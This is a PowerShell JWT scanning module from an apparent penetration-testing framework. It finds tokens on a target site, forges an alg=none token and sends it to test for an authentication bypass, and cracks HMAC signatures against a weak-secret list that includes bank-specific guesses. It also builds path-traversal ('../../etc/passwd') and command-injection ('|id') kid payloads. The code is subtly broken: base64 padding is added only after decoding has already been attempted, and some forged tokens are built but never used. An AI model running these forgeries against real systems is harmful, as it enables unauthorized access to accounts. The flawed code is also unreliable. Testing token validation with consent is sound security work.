#requires -Version 5.1
# PEN Framework - JSON Web Token Security Testing Module

function Start-JWTScanner {
    param([string]$Domain, [string]$Url = "https://$Domain")
    Write-Log "Starting JWT security scan on $Domain" "Cyan" "*"

    $results = @()
    $jwtTokens = Invoke-JWTDiscovery -Url $Url -Domain $Domain

    foreach ($token in $jwtTokens) {
        $results += Invoke-JWTAnalyze -Token $token -Url $Url -Domain $Domain
    }

    Write-Log "JWT scan complete - analyzed $($jwtTokens.Count) token(s), $($results.Count) findings" "Green" "*"
    return $results
}

function Invoke-JWTDiscovery {
    param([string]$Url, [string]$Domain)
    $results = @()

    try {
        $resp = Invoke-WebRequestSafe -Uri $Url -Timeout 10
        if (-not $resp) { return $results }

        $authHeader = $null
        foreach ($h in $resp.Headers.Keys) {
            if ($h -eq 'Authorization' -or $h -eq 'authorization' -or $h -eq 'Set-Cookie' -or $h -eq 'set-cookie') {
                $val = $resp.Headers[$h]
                $jwtMatches = [regex]::Matches($val, 'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+')
                foreach ($m in $jwtMatches) { if ($m.Value -notin $results) { $results += $m.Value } }
            }
        }

        if ($resp.Content) {
            $jwtInBody = [regex]::Matches($resp.Content, 'eyJ[A-Za-z0-9_-]{10,}\.eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}')
            foreach ($m in $jwtInBody) {
                $token = $m.Value
                $parts = $token.Split('.')
                if ($parts.Count -eq 3 -and $token -notin $results) { $results += $token }
            }

            $bearerMatches = [regex]::Matches($resp.Content, 'bearer\s+(eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+)', [System.Text.RegularExpressions.RegexOptions]::IgnoreCase)
            foreach ($m in $bearerMatches) { if ($m.Groups[1].Value -notin $results) { $results += $m.Groups[1].Value } }
        }

        $cookies = if ($resp.Headers['Set-Cookie']) { $resp.Headers['Set-Cookie'] } elseif ($resp.Headers['set-cookie']) { $resp.Headers['set-cookie'] }
        if ($cookies) {
            $cookieStr = if ($cookies -is [string]) { $cookies } else { $cookies -join '; ' }
            $jwtInCookie = [regex]::Matches($cookieStr, 'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+')
            foreach ($m in $jwtInCookie) { if ($m.Value -notin $results) { $results += $m.Value } }
        }
    } catch {}

    return $results
}

function Invoke-JWTAnalyze {
    param([string]$Token, [string]$Url, [string]$Domain)
    $results = @()

    $parts = $Token.Split('.')
    if ($parts.Count -ne 3) { return $results }

    $decodedHeader = $null
    $decodedPayload = $null

    try {
        $headerBytes = [Convert]::FromBase64String($parts[0] -replace '-','+' -replace '_','/' -replace '\s','')
        while ($headerBytes.Length % 4 -ne 0) { $headerBytes += 0x3d }
        $decodedHeader = [System.Text.Encoding]::UTF8.GetString($headerBytes)
    } catch { return $results }

    try {
        $payloadBytes = [Convert]::FromBase64String($parts[1] -replace '-','+' -replace '_','/' -replace '\s','')
        while ($payloadBytes.Length % 4 -ne 0) { $payloadBytes += 0x3d }
        $decodedPayload = [System.Text.Encoding]::UTF8.GetString($payloadBytes)
    } catch { return $results }

    $headerObj = $null
    try { $headerObj = $decodedHeader | ConvertFrom-Json -ErrorAction SilentlyContinue } catch {}

    $payloadObj = $null
    try { $payloadObj = $decodedPayload | ConvertFrom-Json -ErrorAction SilentlyContinue } catch {}

    if (-not $headerObj -or -not $payloadObj) { return $results }

    $alg = $headerObj.alg
    $typ = $headerObj.typ
    $kid = $headerObj.kid
    $jku = $headerObj.jku
    $jwk = $headerObj.jwk

    Add-Finding -Type "JWT/" -Severity "Info" -Domain $Domain -Url $Url -Finding "JWT Token Discovered" -Detail "Algorithm: $alg, Type: $typ, Payload: $decodedPayload" -Recommendation "Review JWT implementation for security best practices." -Confidence 90

    if ($alg -eq 'none' -or $alg -eq 'None' -or $alg -eq 'NONE') {
        Add-Finding -Type "JWT/" -Severity "Critical" -Domain $Domain -Url $Url -Finding "JWT alg=none Attack" -Detail "Token algorithm is 'none'. Attacker can forge tokens without a signature." -Recommendation "Reject tokens with alg=none. Validate signature algorithm against an allowlist." -Confidence 100

        $forgedHeader = '{"alg":"none","typ":"JWT"}'
        $forgedPayload = $payloadObj | ConvertTo-Json -Compress -Depth 10
        $forgedToken = "$([Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes($forgedHeader)) -replace '=','' -replace '/','_' -replace '\+','-').$([Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes($forgedPayload)) -replace '=','' -replace '/','_' -replace '\+','-')."
        try {
            $forgedResp = Invoke-WebRequestSafe -Uri $Url -Timeout 8 -Headers @{"Authorization"="Bearer $forgedToken"}
            if ($forgedResp -and $forgedResp.StatusCode -eq 200) {
                Add-Finding -Type "JWT/" -Severity "Critical" -Domain $Domain -Url $Url -Finding "CONFIRMED JWT alg=none Bypass" -Detail "Server accepted a forged JWT with alg=none. Full authentication bypass confirmed." -Recommendation "Immediately fix JWT validation to reject alg=none tokens." -Confidence 100
            }
        } catch {}
    }

    if ($alg -eq 'HS256' -or $alg -eq 'HS384' -or $alg -eq 'HS512') {
        Add-Finding -Type "JWT/" -Severity "Medium" -Domain $Domain -Url $Url -Finding "JWT Uses Symmetric Algorithm (HMAC)" -Detail "Algorithm: $alg. If the public key is leaked, algorithm confusion attacks are possible." -Recommendation "Use RS256/ES256 asymmetric algorithms for server-to-server tokens." -Confidence 60

        $weakSecrets = @("secret", "password", "123456", "secret123", "changeme", "admin", "key", "token", "jwt_secret", "mysecret", "supersecret", "pass", "jwt", "test", "p@ssw0rd", "secretkey", "privatekey", "s3cr3t", "letmein", "welcome", "qwerty", "123456789", "abc123", "Password1", "jwt_secret_key", "my-secret-key", "token_secret", "app_secret", "api_secret", "signing_key", "hmac_secret", "mellat_secret", "tejarat_secret")
        $signature = $parts[2]
        foreach ($secret in $weakSecrets) {
            try {
                $hmac = New-Object System.Security.Cryptography.HMACSHA256
                $hmac.Key = [System.Text.Encoding]::UTF8.GetBytes($secret)
                $computedHash = $hmac.ComputeHash([System.Text.Encoding]::UTF8.GetBytes("$($parts[0]).$($parts[1])"))
                $computedSig = ([Convert]::ToBase64String($computedHash) -replace '=','' -replace '/','_' -replace '\+','-')
                if ($computedSig -eq $signature) {
                    Add-Finding -Type "JWT/" -Severity "Critical" -Domain $Domain -Url $Url -Finding "JWT Weak HMAC Secret Cracked" -Detail "JWT HMAC secret cracked: '$secret'. Token can be forged by anyone." -Recommendation "Use a strong random secret (256+ bits). Rotate immediately." -Confidence 100
                    break
                }
            } catch {}
        }
    }

    if ($kid) {
        Add-Finding -Type "JWT/" -Severity "High" -Domain $Domain -Url $Url -Finding "JWT kid Header Present" -Detail "kid (Key ID): $kid. May be vulnerable to directory traversal or SQL injection if not validated." -Recommendation "Validate kid against an allowlist. Prevent path traversal in kid lookup." -Confidence 70

        $kidPayloads = @(
            @{kid='../../etc/passwd'; desc='Path traversal in kid'}
            @{kid='|id'; desc='Command injection in kid'}
            @{kid=''; desc='Empty kid'}
        )
        foreach ($kp in $kidPayloads) {
            $forgedHeaderKid = "{`"alg`":`"HS256`",`"typ`":`"JWT`",`"kid`":`"$($kp.kid)`"}"
            $forgedTokenKid = "$([Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes($forgedHeaderKid)) -replace '=','' -replace '/','_' -replace '\+','-').$([Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes($decodedPayload)) -replace '=','' -replace '/','_' -replace '\+','-').signature"
            Add-Finding -Type "JWT/" -Severity "High" -Domain $Domain -Url $Url -Finding "JWT kid Injection Vector" -Detail "Potential kid attack vector: $($kp.desc). Payload: $($kp.kid)" -Recommendation "Sanitize kid parameter. Use an allowlist for key IDs." -Confidence 65
        }
    }

    if ($jku) {
        Add-Finding -Type "JWT/" -Severity "High" -Domain $Domain -Url $Url -Finding "JWT jku Header Present" -Detail "JKU (JWK Set URL): $jku. May allow SSRF if server fetches the URL." -Recommendation "Validate jku against an allowlist. Disable jku if not needed." -Confidence 70
    }

    if ($jwk) {
        Add-Finding -Type "JWT/" -Severity "Critical" -Domain $Domain -Url $Url -Finding "JWT jwk (Embedded Key) Header Present" -Detail "Server accepts embedded JWK in the header. Attacker can provide their own public key and forge tokens." -Recommendation "Reject tokens with embedded jwk. Use a jku allowlist instead." -Confidence 85
    }

    if ($payloadObj.exp) {
        $expUnix = $payloadObj.exp
        try {
            $expDate = [DateTimeOffset]::FromUnixTimeSeconds($expUnix).LocalDateTime
            if ($expDate -lt (Get-Date)) {
                Add-Finding -Type "JWT/" -Severity "High" -Domain $Domain -Url $Url -Finding "JWT Token Expired" -Detail "Token expired at $expDate. If the server still accepts it, it is vulnerable to expired token reuse." -Recommendation "Server must reject expired tokens." -Confidence 50
            }
        } catch {}
    }

    $sensitiveClaims = @("role", "admin", "isAdmin", "is_admin", "isadmin", "group", "groups", "scope", "scopes", "permissions", "permission", "access_level", "user_type", "account_type", "privilege", "privileges", "is_admin", "is_superuser", "is_staff", "is_verified", "email_verified", "email_confirm", "2fa", "mfa", "totp", "otp")
    foreach ($sc in $sensitiveClaims) {
        if ($decodedPayload -match "\`"$sc\`":") {
            Add-Finding -Type "JWT/" -Severity "Low" -Domain $Domain -Url $Url -Finding "JWT Sensitive Claim: $sc" -Detail "Token contains claim '$sc' which may control authorization. Value may be tamperable." -Recommendation "Ensure authorization claims are verified server-side, not from the token alone." -Confidence 50
        }
    }

    if ($alg -match 'RS|ES|PS') {
        $forgedHeaderAlgConfusion = "{`"alg`":`"HS256`",`"typ`":`"JWT`"}"
        $forgedTokenAC = "$([Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes($forgedHeaderAlgConfusion)) -replace '=','' -replace '/','_' -replace '\+','-').$([Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes($decodedPayload)) -replace '=','' -replace '/','_' -replace '\+','-').signature"
        Add-Finding -Type "JWT/" -Severity "Critical" -Domain $Domain -Url $Url -Finding "JWT Algorithm Confusion Possible" -Detail "Server uses $alg (asymmetric). If the public key is leaked, attacker can forge tokens using HS256 with the public key as the HMAC secret." -Recommendation "Always validate algorithm against an allowlist. Use separate keys for signing and verification." -Confidence 70
    }

    return $results
}

$global:SOJWTLoaded = $true
Write-Log "JWT Scanner module loaded" -Color "Green"
